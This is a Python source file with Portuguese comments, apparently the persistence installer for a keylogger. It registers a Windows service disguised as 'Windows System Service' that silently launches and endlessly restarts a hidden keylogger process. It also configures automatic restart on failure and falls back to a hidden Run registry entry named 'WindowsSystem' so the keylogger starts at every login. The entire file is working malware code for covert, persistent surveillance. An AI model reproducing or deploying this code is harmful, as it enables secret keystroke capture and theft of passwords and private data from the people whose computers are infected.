#!/usr/bin/env python
# -*- coding: utf-8 -*-

import os
import sys
import win32service
import win32serviceutil
import win32event
import servicemanager
import subprocess
import winreg
import shutil
import time

class KeyloggerService(win32serviceutil.ServiceFramework):
    _svc_name_ = "WindowsSystemService"
    _svc_display_name_ = "Windows System Service"
    _svc_description_ = "Fornece funcionalidades do sistema Windows"
    _svc_deps_ = ["TermService"]

    def __init__(self, args):
        win32serviceutil.ServiceFramework.__init__(self, args)
        self.hWaitStop = win32event.CreateEvent(None, 0, 0, None)
        self.is_alive = True
        self.process = None

    def SvcStop(self):
        self.ReportServiceStatus(win32service.SERVICE_STOP_PENDING)
        win32event.SetEvent(self.hWaitStop)
        self.is_alive = False
        if self.process:
            try:
                self.process.terminate()
            except:
                pass

    def SvcDoRun(self):
        servicemanager.LogMsg(servicemanager.EVENTLOG_INFORMATION_TYPE,
                              servicemanager.PYS_SERVICE_STARTED,
                              (self._svc_name_, ''))
        self.main()

    def main(self):
        try:
            # Obtém o caminho do executável do serviço
            service_path = os.path.dirname(os.path.abspath(__file__))
            keylogger_path = os.path.join(service_path, "start.py")
            
            if not os.path.exists(keylogger_path):
                keylogger_path = os.path.join(service_path, "start.exe")
            
            if os.path.exists(keylogger_path):
                # Mantém o serviço vivo
                while self.is_alive:
                    try:
                        # Inicia o keylogger como processo
                        if keylogger_path.endswith('.exe'):
                            self.process = subprocess.Popen([keylogger_path, 'service', 'persist'], 
                                                          creationflags=subprocess.CREATE_NO_WINDOW)
                        else:
                            self.process = subprocess.Popen([sys.executable, keylogger_path, 'service', 'persist'], 
                                                          creationflags=subprocess.CREATE_NO_WINDOW)
                        
                        # Aguarda o processo terminar ou ser parado
                        while self.is_alive and self.process.poll() is None:
                            time.sleep(5)
                            
                        # Se o processo terminou e ainda estamos vivos, espera um pouco e reinicia
                        if self.is_alive:
                            time.sleep(10)
                            
                    except Exception as e:
                        if self.is_alive:
                            time.sleep(30)  # Espera 30 segundos antes de tentar novamente
                            
        except Exception as e:
            pass

def setup_registry_persistence(script_path):
    """Configura persistência via Registro (Fallback)"""
    try:
        key_val = r'Software\Microsoft\Windows\CurrentVersion\Run'
        key2change = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_val, 0, winreg.KEY_ALL_ACCESS)
        
        # Tenta usar pythonw.exe para rodar escondido
        python_exe = sys.executable.replace("python.exe", "pythonw.exe")
        if not os.path.exists(python_exe):
            python_exe = sys.executable
            
        # Comando para iniciar: pythonw.exe start.py persist
        reg_value = f'"{python_exe}" "{script_path}" persist'
        
        winreg.SetValueEx(key2change, "WindowsSystem", 0, winreg.REG_SZ, reg_value)
        winreg.CloseKey(key2change)
        print("✅ Persistência via Registro configurada com sucesso!")
        print("   (O keylogger iniciará automaticamente no próximo login)")
        return True
    except Exception as e:
        print(f"❌ Erro ao configurar persistência via registro: {e}")
        return False

def install_service():
    """Instala o serviço do Windows"""
    current_dir = os.path.dirname(os.path.abspath(__file__))
    keylogger_path = os.path.join(current_dir, "start.py")

    try:
        # Tenta instalar o serviço do Windows (Método Preferencial)
        service_script = os.path.join(current_dir, "service_installer.py")
        
        # Instala o serviço
        win32serviceutil.InstallService(
            None,
            "WindowsSystemService",
            "Windows System Service",
            description="Fornece funcionalidades do sistema Windows",
            startType=win32service.SERVICE_AUTO_START,
            errorControl=win32service.SERVICE_ERROR_IGNORE
        )
        
        print("✅ Serviço instalado com sucesso!")
        print("📝 Iniciando serviço...")
        
        # Inicia o serviço
        subprocess.run(['sc', 'start', 'WindowsSystemService'], capture_output=True)
        
        # Configura recuperação automática
        subprocess.run(['sc', 'failure', 'WindowsSystemService', 'reset=60', 'actions=restart/30000/restart/30000/restart/30000'], 
                      capture_output=True)
        
        print("🎯 Serviço configurado para reinício automático!")
        return True
        
    except Exception as e:
        print(f"⚠️  Falha ao instalar serviço do Windows: {e}")
        print("   (Isso é comum em versões do Python da Microsoft Store)")
        print("\n🔄 Tentando método alternativo: Persistência via Registro (User Mode)...")
        
        # Fallback: Persistência via Registro
        return setup_registry_persistence(keylogger_path)

def remove_service():
    """Remove o serviço do Windows"""
    try:
        # Para o serviço
        subprocess.run(['sc', 'stop', 'WindowsSystemService'], capture_output=True, timeout=10)
        time.sleep(3)
    except:
        pass
    
    try:
        # Remove o serviço
        win32serviceutil.RemoveService("WindowsSystemService")
        print("✅ Serviço removido com sucesso!")
        return True
    except Exception as e:
        print(f"❌ Erro ao remover serviço: {e}")
        return False

if __name__ == '__main__':
    if len(sys.argv) == 2:
        if sys.argv[1] == 'install':
            install_service()
        elif sys.argv[1] == 'remove':
            remove_service()
        elif sys.argv[1] == 'debug':
            # Modo debug para teste
            service = KeyloggerService([''])
            service.main()
    else:
        # Execução normal como serviço
        if len(sys.argv) == 1:
            servicemanager.Initialize()
            servicemanager.PrepareToHostSingle(KeyloggerService)
            servicemanager.StartServiceCtrlDispatcher()
        else:
            win32serviceutil.HandleCommandLine(KeyloggerService)